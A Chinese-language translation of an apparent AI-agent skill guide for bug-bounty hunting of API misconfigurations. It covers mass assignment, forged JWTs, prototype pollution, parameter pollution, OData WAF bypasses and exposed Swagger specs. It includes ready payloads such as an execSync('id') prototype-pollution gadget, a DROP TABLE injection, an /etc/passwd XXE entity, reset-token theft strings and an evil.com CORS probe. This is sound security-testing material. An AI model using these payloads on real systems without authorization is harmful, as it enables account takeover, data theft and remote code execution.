---
name: hunt-api-misconfig
description: "Hunt API security misconfiguration — mass assignment, prototype pollution, HTTP verb tampering. Mass assignment: send {is_admin:true, role:admin, verified:true} on profile/account/reset endpoints — server blindly applies. JWT signature/crypto forging (alg:none, key confusion, kid/jku) is owned by hunt-jwt-crypto; this skill covers only non-crypto JWT handling. Prototype pollution: __proto__ injection in JSON merge / Object.assign / lodash _.merge → polluted prototype reaches sink (RCE in Node, XSS in browser). HTTP verb: GET-bypass-CSRF, X-HTTP-Method-Override, TRACE enabled. Detection: API responses with extra fields, JWTs in headers (decode at jwt.io). CORS misconfiguration (reflect-any-origin, null origin, subdomain-regex bypass, postMessage) is owned by hunt-cors. Use when hunting API misconfigs, mass-assignment, prototype pollution (JWT crypto → hunt-jwt-crypto)."
sources: hackerone_public, owasp_api_top10_2023, public_research
report_count: 0
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-api-misconfig/SKILL.md](../../../../skills/hunt-api-misconfig/SKILL.md)

## 12. API 安全配置错误

### 批量赋值（Mass Assignment）

```javascript
User.update(req.body)  // body has {"role": "admin"} → privilege escalation
```

### JWT None 算法

```python
header = {"alg": "none", "typ": "JWT"}
payload = {"sub": 1, "role": "admin"}
token = base64(header) + "." + base64(payload) + "."  # no signature
```

### JWT RS256 → HS256 算法混淆

```python
# Get server's public key from /.well-known/jwks.json
# Sign token with public key as HMAC secret
token = jwt.encode({"sub": "admin", "role": "admin"}, pub_key, algorithm="HS256")
# Server uses RS256 key as HS256 secret → accepts it
```

### 原型链污染（Prototype Pollution）

```javascript
// Server-side — Node.js merge without protection
{"__proto__": {"admin": true}}
{"constructor": {"prototype": {"admin": true}}}
// URL: ?__proto__[isAdmin]=true&__proto__[role]=superadmin
```

对于服务端原型链污染，先寻找对象合并原语（object merge primitive），再寻找 sink。优先选择个人资料、地址、偏好设置、设置、购物车、管理作业、导入或 webhook 配置等 JSON/对象更新端点。不要止步于对 `__proto__` 返回 200 响应；要证明被污染的原型状态确实在后续操作中生效。

挖掘顺序：

1. **寻找对象更新端点。** 优先选择接受多个命名字段或 JSON 对象的端点。当应用接受表单时，同时尝试 JSON 和表单编码。必要时包含 CSRF/会话字段。
2. **污染无害的标记属性。** 发送如下变体：

```
{"__proto__":{"polluted":"pp-1337"}}
{"constructor":{"prototype":{"polluted":"pp-1337"}}}
__proto__[polluted]=pp-1337
constructor[prototype][polluted]=pp-1337
```

3. **触发独立的 sink。** 污染后，请求账户/资料/管理/作业/导出/搜索/渲染端点并与基线对比。强信号包括 JSON 默认值发生变化、出现意外字段、提及对象属性的服务器错误、作业输出变化、模板/渲染错误，或命令/作业行为变化。
4. **仅通过已探明的 sink 进行升级。** 候选属性取决于 sink：

```
{"__proto__":{"json spaces":10}}
{"__proto__":{"status":555}}
{"__proto__":{"isAdmin":true,"role":"admin"}}
{"__proto__":{"shell":"/bin/bash","argv0":"node","NODE_OPTIONS":"--inspect"}}
{"__proto__":{"execArgv":["--eval","process.mainModule.require('child_process').execSync('id')"]}}
```

5. **对于数据外带实验环境或真实影响，优先使用非破坏性证明。** 如果管理作业、诊断、导出或渲染端点会消费被污染的默认值，仅在获得授权时使用标记或读取环境/密钥。在生产环境中，除非范围明确允许访问数据，否则止步于受控标记。

### 后端 URL / REST URL 构造中的服务端参数污染

当某个前端表单或端点看似代表你调用服务端 API（密码重置、账户查询、资料获取、产品查询、库存检查、搜索）时使用本节。该漏洞不是普通的客户端查询污染。服务器接收你的输入并将其插值到后端 URL 路径或查询字符串中，例如：

```
/api/internal/users/<username>/field/email
/api/users/<id>
/api/users?username=<username>&field=email
```

挖掘顺序：

1. **找到该流程并阅读客户端请求。** 获取页面及引用的任何 JavaScript。查找表单 action、`fetch(...)`、隐藏的 CSRF 字段以及浏览器发送的确切参数名。如果存在重置/账户表单，先用已知用户名测试，以了解正常的成功/错误响应形态。
2. **判断输入落在后端路径还是查询中。** 在输入中发送 URL 元字符：`#`、`?`、`&x=y`、`/`、`../`，以及编码形式 `%23`、`%3f`、`%26x=y`、`%2f`、`%2e%2e%2f`。诸如 `Invalid route`、`API definition`、`unsupported field` 之类明显不同的错误，或返回字段发生变化，意味着你的值正被服务端 URL 路由器解释，而不仅仅被作为文本校验。
3. **使用路径穿越在服务端 URL 内部移动。** 如果 `username/../other-user` 改变了所引用的账户，说明输入位于 REST 路径段中。然后尝试追加路由片段，如 `/field/email`、`/field/id`、`/field/username`、`/field/passwordResetToken`，并在后端 URL 解析器认可片段时，用 `#` 或 `%23` 截断原始后端路径的其余部分。
4. **从错误中发掘 API 文档。** 当错误提示查阅 API 定义时，探测常见文档/规范路径：`/openapi.json`、`/swagger.json`、`/api-docs`、`/api/swagger.json`、`/swagger/v1/swagger.json`、`/v3/api-docs`，以及尝试从存在漏洞的后端路由通过路径穿越到达规范的变体。规范文档或有描述性的路由错误会告诉你有效的资源名和字段名。
5. **仅为证明影响而利用。** 对于密码重置/账户查询流程，最强的证明是获取其他用户的敏感字段（如重置令牌或密钥），然后在正常应用流程中使用该令牌完成账户接管。不要止步于 `Invalid route`；把错误作为路由反馈来使用。

可尝试的 payload 模式（根据观察到的参数名调整）：

```
username=administrator%23
username=administrator%3f
username=administrator%2f..%2fvictimuser
username=administrator/../victimuser
username=administrator/field/email%23
username=administrator/field/id%23
username=administrator/field/passwordResetToken%23
username=administrator%2ffield%2fpasswordResetToken%23
```

### CORS 利用

```bash
# Test: reflected origin + credentials
curl -s -I -H "Origin: https://evil.com" https://target.com/api/user/me
# If: Access-Control-Allow-Origin: https://evil.com + Access-Control-Allow-Credentials: true
# → CRITICAL: attacker reads credentialed responses
```

---

## OData $filter / $select / $expand WAF 黑名单绕过（2024-2026 攻击面）

OData（Open Data Protocol）是 **SharePoint、Microsoft Dynamics 365 / Power Platform、SAP NetWeaver Gateway / Fiori** 以及任何使用 `Microsoft.AspNetCore.OData` 的 ASP.NET WebAPI 项目背后的查询层。它暴露形似 SQL 的查询运算符（`eq`、`ne`、`and`、`or`、`substringof`、`startswith`、`tolower`、`concat`、`replace`），看起来像 SQL 但并非 SQL——这意味着基于关键词黑名单的 WAF 在 OData 流量上通常默认放行。

### 攻击类别 1：通过 `startswith` / `substringof` 进行布尔逻辑盲注提取

```
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'a')
GET /_api/data/contacts?$filter=startswith(adx_identity_passwordhash,'aa')
```

逐字符迭代前缀；响应数量（或 `@odata.count`）是确认前缀是否正确的布尔预言机。无需 SQLi 引擎，也无需 `'`/`--` 字符——WAF 只看到合法的 OData 关键词。该问题于 2023 年 12 月从 Microsoft Dynamics 365 / Power Apps Portals 中提取出**密码哈希、姓名、邮箱、地址和财务数据**；Microsoft 于 2024 年 5 月修复。（[Stratus Security 报告](https://www.stratussecurity.com/post/critical-microsoft-365-vulnerability)，[The Hacker News 2025 年 1 月报道](https://thehackernews.com/2025/01/severe-security-flaws-patched-in.html)）

### 攻击类别 2：`$orderby` / `$select` 列泄露绕过

```
GET /api/data/v9.0/contacts?$orderby=emailaddress1 desc&$select=fullname
```

`$orderby` 接受用户没有 `$select` 权限的列名，但引擎仍然按其排序——返回的顺序会泄露受保护的列。列级 ACL 只在投影（`$select`）上执行，而不会在 `$orderby` / `$filter` 上执行——同一受保护列，不同代码路径。这是同一 Dynamics 365 披露中的第二个 Stratus 发现；据 Stratus 所说，它“比第一个更危险，因为它直接返回了数据”。

### 攻击类别 3：`$batch` multipart/mixed → 逐请求 WAF 签名漏掉子操作

```
POST /odata/$batch  Content-Type: multipart/mixed; boundary=batch_1
--batch_1
Content-Type: application/http
GET Users?$filter=1 eq 1 HTTP/1.1
--batch_1--
```

只扫描外层请求体（或无法原生解析 `multipart/mixed`）的 WAF 会跳过每一个内部操作。ModSecurity 历史上拒绝 `multipart/mixed`（[Issue #3296](https://github.com/owasp-modsecurity/ModSecurity/issues/3296)）；F5 直到 Advanced WAF v16.1 才加入原生批处理解析（[F5 SAP-Fiori 公告](https://www.f5.com/company/blog/securing-sap-fiori-http-batched-requests-odata-with-f5-advance)）。2025 年的 WAFFLED 论文（[arXiv 2503.10846](https://arxiv.org/html/2503.10846v1)）将这种解析差异绕过类别推广到 5 大主流 WAF。

### 攻击类别 4：编码 / 非规范运算符 → 关键词黑名单绕过

```
GET /api?%24filter=Name%20eq%20'x'%20or%201%20eq%201   # URL-encoded $
GET /api?%2524filter=...                                # double-encoded
GET /Users(1)/$value                                    # path-segment style
```

大小写混合的运算符（`Eq`、`EQ`）以及冷僻的运算符（`substringof`、`tolower`、`concat`、`replace`）看起来不像 `SELECT`/`UNION`，因此 SQLi 关键词签名从不会触发。以字面字符串 `$filter` 为关键字的 WAF 两种形式都看不到——但 OData 服务器在评估谓词之前会对两者进行规范化。自 Kalra 在 Black Hat AD 2012 上记录以来，这就是典型的 OData 与 WAF 之间的阻抗失配。（[OWASP 双重编码](https://owasp.org/www-community/Double_Encoding)）

### 攻击类别 5：当库原样传递 filter 时，OData → 真正的 SQLi

```
$filter=Name eq 'x'); DROP TABLE Users--'
```

仅当 OData 层将字符串拼接进 SQL 而非使用 LINQ 时才会触发。记录于 [OData/WebApi Issue #2352](https://github.com/OData/WebApi/issues/2352)。XML 反序列化变体：**CVE-2019-17554**（Apache Olingo OData 4.0.0-4.6.0，通过 `application/xml` 请求体中的 `<!DOCTYPE foo [<!ENTITY x SYSTEM "file:///etc/passwd">]>` 实现 XXE，CVSS 7.5）。DoS 变体：**CVE-2018-8269**（Microsoft.Data.OData 深层 `$filter` 递归 → 栈溢出）。

### 额外收获：`$expand` 导航属性 IDOR

```
GET /Orders?$expand=Customer($expand=PaymentMethods($expand=Card))
```

授权装饰器只作用于顶层实体集；引擎沿导航属性进行连接时不会对连接后的实体重新检查 ACL。与 2021 年 PowerApps Portals 38M 条记录大规模泄露的根本原因相同（[UpGuard 报告](https://www.upguard.com/breaches/power-apps)）。

### 检测启发式

- 响应头：`OData-Version: 4.0` / `DataServiceVersion: 3.0`；URL 路径 `/_api/`、`/odata/`、`/_vti_bin/`、`/api/data/v9.x/`、`/sap/opu/odata/`。
- 尝试 `$metadata` → 如果可匿名访问，完整 schema（实体集、导航属性、函数导入）就归你了。
- 用 `$filter=1 eq 1`、`$top=1`、`$select=*` 探测每个实体集，然后测试 `$orderby=<column-you-shouldnt-see>` 以检查列级 ACL。
- 以三种方式（`$filter=`、`%24filter=`、`%2524filter=`）以及通过 `$batch` 发送相同 payload——WAF 行为不一致即可确认解析差异漏洞。

---

## NSwag / Swagger / OpenAPI 规范暴露（2024-2026 攻击面）

NSwag 是 ASP.NET Core 的 Swagger/OpenAPI 工具链。许多 .NET 6/7/8 项目默认启用其路由（`/swagger`、`/swagger/v1/swagger.json`、`/swagger/index.html`），而开发者会在生产环境中保留它们。暴露的规范会披露每个端点、HTTP 方法、参数名 + 类型 + 格式 + 最大长度、模型、校验规则——一份完整的 JSON 攻击地图。

### 默认发现路径（交叉引用 `web2-recon`）

```
# NSwag / Swashbuckle (ASP.NET Core)
/swagger, /swagger/index.html, /swagger/v1/swagger.json, /swagger/v2/swagger.json, /swagger/v3/swagger.json
/swagger-ui, /swagger-ui/, /swagger-ui.html, /api-docs
/nswag, /nswag/index.html, /api/swagger, /api/swagger.json, /api/openapi.json

# Generic OpenAPI
/openapi, /openapi.json, /openapi.yaml, /.well-known/openapi.json

# Java / Spring (Springfox / springdoc)
/v2/api-docs, /v3/api-docs, /v3/api-docs.yaml, /swagger-resources

# Python (FastAPI / Connexion)
/docs, /redoc, /openapi.json

# Quarkus
/q/openapi, /q/swagger-ui

# GraphQL adjacent
/graphql, /graphiql, /playground, /altair, /voyager
```

工具：`kiterunner` 原生支持 OpenAPI；`sj`（Swagger Jacker）、`apidetector`、`XSSwagger`。

### 攻击链

**A. 规范泄露 → 大规模 IDOR / BOLA。** 规范列出每一个 `GET /api/v1/users/{userId}/...`。`jq '.paths | keys' swagger.json` → 通过 Autorize/`ffuf -mc 200` 将 `{userId}` 替换为受害者 ID。常见情形：规范泄露了 `/api/admin/users/{id}/reset-password` 的文档，但控制器缺少 `[Authorize(Roles="Admin")]`——低权限账户接管。

**B. 规范泄露 → 批量赋值 payload 构造。** `components.schemas.UserUpdateDto` 枚举每个模型字段，包括 `isAdmin`、`emailVerified`、`tenantId`、`role`。攻击者将 schema 原样复制到 `PATCH /users/me` 并添加特权字段。当 DTO 未拆分为读/写模型时，服务器的 `[FromBody]` 绑定器会接受它们。

**C. 隐藏端点。** 规范记录了没有任何前端 UI 引用的 `/internal/*`、`/debug/*`、`/v0/*`、`/legacy/*` 路由。这些路由可访问，但未被 WAF 规则覆盖，且在认证审查中经常被跳过。

**D. Swagger UI configUrl 接管。** Swagger UI 从 `?configUrl=` 加载其配置。若未进行清理，攻击者可托管恶意 OpenAPI 规范，向受害者发送指向*合法* Swagger UI 且带 `?configUrl=https://evil/spec.json` 的链接。规范中的路由指回合法源，因此受害者的“Try It Out”点击会发起同源已认证请求。（[HackerOne #3124103 —— 美国国防部 Swagger UI 注入，2025 年 5 月](https://hackerone.com/reports/3124103)）

### 已披露案例

- **CVE-2018-25031** —— Swagger UI ≤ 4.1.2 通过 URL 参数进行规范注入；广泛影响 org.webjars:swagger-ui（嵌入 Swashbuckle 和 NSwag 包中）。
- **Swagger UI DOM XSS（3.14.1 → 3.38.0）** —— 过时的捆绑 DOMPurify + 远程规范加载 → 受害者浏览器中的任意 JS（[Vidoc Security Lab 报告](https://blog.vidocsecurity.com/blog/hacking-swagger-ui-from-xss-to-account-takeovers)，[PortSwigger Daily Swig](https://portswigger.net/daily-swig/widespread-swagger-ui-library-vulnerability-leads-to-dom-xss-attacks)）。已在 PayPal、Atlassian、Microsoft、GitLab、Yahoo 线上报告。
- **HackerOne #3124103** —— 美国国防部，Swagger UI 注入（2025 年 5 月）。
- **HackerOne #2534300** —— Ionity GmbH，Swagger UI 中的 HTML 注入。
- **HackerOne #1656650** —— 通过 Swagger UI `url=` 参数的反射型 XSS。
- **CloudSEK 威胁情报（2024）** —— 攻击者滥用暴露的 `swagger-ui` 调用已认证企业的 WhatsApp 发送消息端点，冒充该公司向客户发信。撰写时 Shodan 上有 6,000+ 个暴露的 Swagger UI 实例。（[CloudSEK 报告](https://www.cloudsek.com/threatintelligence/threat-actors-use-exposed-swagger-ui-to-misuse-a-companys-endpoints-and-target-customers)）
- **CVE-2023-38337** —— `rswag`（Ruby Swagger 工具链）目录穿越——提醒我们规范端点本身就是攻击面。

### 检测清单

1. 在所有子域名集上用 httpx 探测上述每个路径；标记状态 200 且 `Content-Type: application/json` 且响应体匹配 `"swagger"` 或 `"openapi"` 的路径。
2. 对每个命中项：`jq '.paths | keys' swagger.json` → 输入 kiterunner / Autorize。
3. `jq '.components.schemas' swagger.json` → 批量赋值字段候选。
4. 对 Swagger UI 的 HTML 做指纹以获取版本字符串；映射到 CVE-2018-25031 / DOM-XSS 对照表。
5. 在每个 Swagger UI 命中项上测试 `?configUrl=` 和 `?url=` 参数的处理。

---

## 相关技能与链

- **`hunt-ato`**：注册/资料处的批量赋值是通向管理员的最快路径。链原语：API 批量赋值 + `hunt-ato` → 注册时设置 `role=admin` → 首次登录即凭特权角色实现 ATO。
- **`hunt-auth-bypass`**：JWT 缺陷会瓦解整个认证层。链原语：JWT `alg=none` + `hunt-auth-bypass` → 将 `sub` 设为受害者 ID 即可冒充任意用户，无需签名。
- **`hunt-rce`**：Node.js 依赖（lodash、mongoose、jQuery）中的原型链污染 gadget 可到达 `child_process.spawn`。链原语：原型链污染（`__proto__.shell=true`）+ `hunt-rce`（Node.js gadget 链）→ API 节点上的 RCE。
- **`hunt-subdomain`**：带通配子域名的 CORS 正则信任了可被接管的 host。链原语：CORS 允许列表 `*.target.com` + 子域名接管 → 攻击者控制的源读取带凭据的 API 响应。
- **`security-arsenal`**：加载 JWT Attack Payloads 章节（alg=none、kid 路径穿越、JWK 注入、嵌入式 JWK）以及 Mass-Assignment Field Wordlist（`is_admin`、`role`、`verified`、`permissions`、`org_id`、`tenant_id`）。
- **`triage-validation`**：应用 Server-Policy-vs-State 闸门：仅有宽松的 CORS 头属于信息性；在报告前要证明实际的跨源带凭据敏感数据读取。
